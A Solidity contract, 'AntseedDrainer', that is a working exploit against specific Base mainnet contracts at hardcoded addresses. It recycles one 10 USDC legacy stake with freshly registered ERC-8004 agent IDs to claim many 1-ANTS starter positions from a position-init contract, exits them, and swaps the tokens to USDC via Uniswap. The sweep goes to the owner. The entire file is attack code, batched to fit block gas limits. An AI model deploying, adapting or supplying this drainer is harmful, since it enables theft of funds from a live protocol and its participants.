// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IERC8004 {
    function register(string calldata agentURI) external returns (uint256);
    function ownerOf(uint256) external view returns (address);
}
interface IStaking {
    function stake(uint256 agentId, uint256 amount) external;
    function unstake() external;
    function getAgentId(address) external view returns (uint256);
    function isStakedAboveMin(address) external view returns (bool);
    function slashing() external view returns (address);
}
interface IPositionInit {
    function initPosition() external returns (uint256);
    function remainingInits() external view returns (uint256);
    function initAmount() external view returns (uint256);
    function initEndEpoch() external view returns (uint64);
}
interface ISellerPools {
    function positions(uint256) external view returns (address owner, uint256 agentId, uint256 amount, uint256 weightAmount, uint64 stakeStartEpoch, uint64 stakeEndEpoch, uint64 closedAtEpoch, bool withdrawn);
    function withdrawStake(uint256) external;
    function currentEpoch() external view returns (uint256);
}
interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

/// @title AntseedDrainer
/// @notice Permissionless drain helper for AntseedPositionInit (Base mainnet, chainId 8453).
///         Uses recycled 10 USDC legacy stake + fresh ERC-8004 agent IDs to claim 1 ANTS
///         starter positions and immediately exits them (0.5 ANTS liquid, 0.5 ANTS burned each).
///         Batched to stay below Base's 40M block gas limit (17 loops per call, ~23M gas).
contract AntseedDrainer {
    address public immutable owner;
    IERC20 public constant USDC = IERC20(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
    IERC20 public constant ANTS = IERC20(0xa87EE81b2C0Bc659307ca2D9ffdC38514DD85263);
    IERC8004 public constant IDENTITY = IERC8004(0x8004A169FB4a3325136EB29fA0ceB6D2e539a432);
    IStaking public constant LEGACY_STAKING = IStaking(0x3652E6B22919bd322A25723B94BB207602E5c8e6);
    IPositionInit public constant POSITION_INIT = IPositionInit(0xB68AD13b681319fcEB6b0A640c2fd96C0138CBc8);
    ISellerPools public constant SELLER_POOLS = ISellerPools(0x8Bf4d39AA13F3CB03F87D9500767fBc4D0940652);
    ISwapRouter02 public constant ROUTER = ISwapRouter02(0x2626664c2603336E57B271c5C0b26F421741e481);
    uint256 public constant STAKE = 10_000_000; // 10 USDC (6 decimals)

    constructor() {
        owner = msg.sender;
        USDC.approve(address(LEGACY_STAKING), type(uint256).max);
        ANTS.approve(address(ROUTER), type(uint256).max);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return 0x150b7a02;
    }

    /// @notice Run `n` loop iterations. Requires >=10 USDC working capital in this contract.
    ///         Working capital is recovered every iteration; early-exit slash is 50% (maxSlashBps=5000).
    function attackBatch(uint256 n) external {
        require(msg.sender == owner, "owner");
        require(USDC.balanceOf(address(this)) >= STAKE, "need 10 USDC working capital");
        for (uint256 i = 0; i < n; i++) {
            uint256 agentId = IDENTITY.register("ipfs://antseed-poc");
            require(IDENTITY.ownerOf(agentId) == address(this), "agent owner");
            LEGACY_STAKING.stake(agentId, STAKE);
            require(LEGACY_STAKING.isStakedAboveMin(address(this)), "min stake");
            require(LEGACY_STAKING.getAgentId(address(this)) == agentId, "agent binding");
            uint256 positionId = POSITION_INIT.initPosition();
            (address posOwner, uint256 pAgentId, uint256 amount,,,,,) = SELLER_POOLS.positions(positionId);
            require(posOwner == address(this) && pAgentId == agentId && amount == 1e18, "bad position");
            LEGACY_STAKING.unstake();
            require(USDC.balanceOf(address(this)) >= STAKE, "stake not recycled");
            SELLER_POOLS.withdrawStake(positionId);
        }
    }

    /// @notice Swap all liquid ANTS to USDC via Uniswap V3 USDC/ANTS 1% pool (fee=10000).
    function sellAnts(uint256 minUsdcOut) external returns (uint256 out) {
        require(msg.sender == owner, "owner");
        uint256 bal = ANTS.balanceOf(address(this));
        require(bal > 0, "no ANTS");
        out = ROUTER.exactInputSingle(
            ISwapRouter02.ExactInputSingleParams({
                tokenIn: address(ANTS),
                tokenOut: address(USDC),
                fee: 10000,
                recipient: address(this),
                amountIn: bal,
                amountOutMinimum: minUsdcOut,
                sqrtPriceLimitX96: 0
            })
        );
    }

    /// @notice Sweep all USDC and ANTS back to `to` (owner only; rescue/exit path).
    function withdrawAll(address to) external {
        require(msg.sender == owner, "owner");
        require(USDC.transfer(to, USDC.balanceOf(address(this))), "USDC sweep failed");
        uint256 antsBal = ANTS.balanceOf(address(this));
        if (antsBal > 0) require(ANTS.transfer(to, antsBal), "ANTS sweep failed");
    }
}
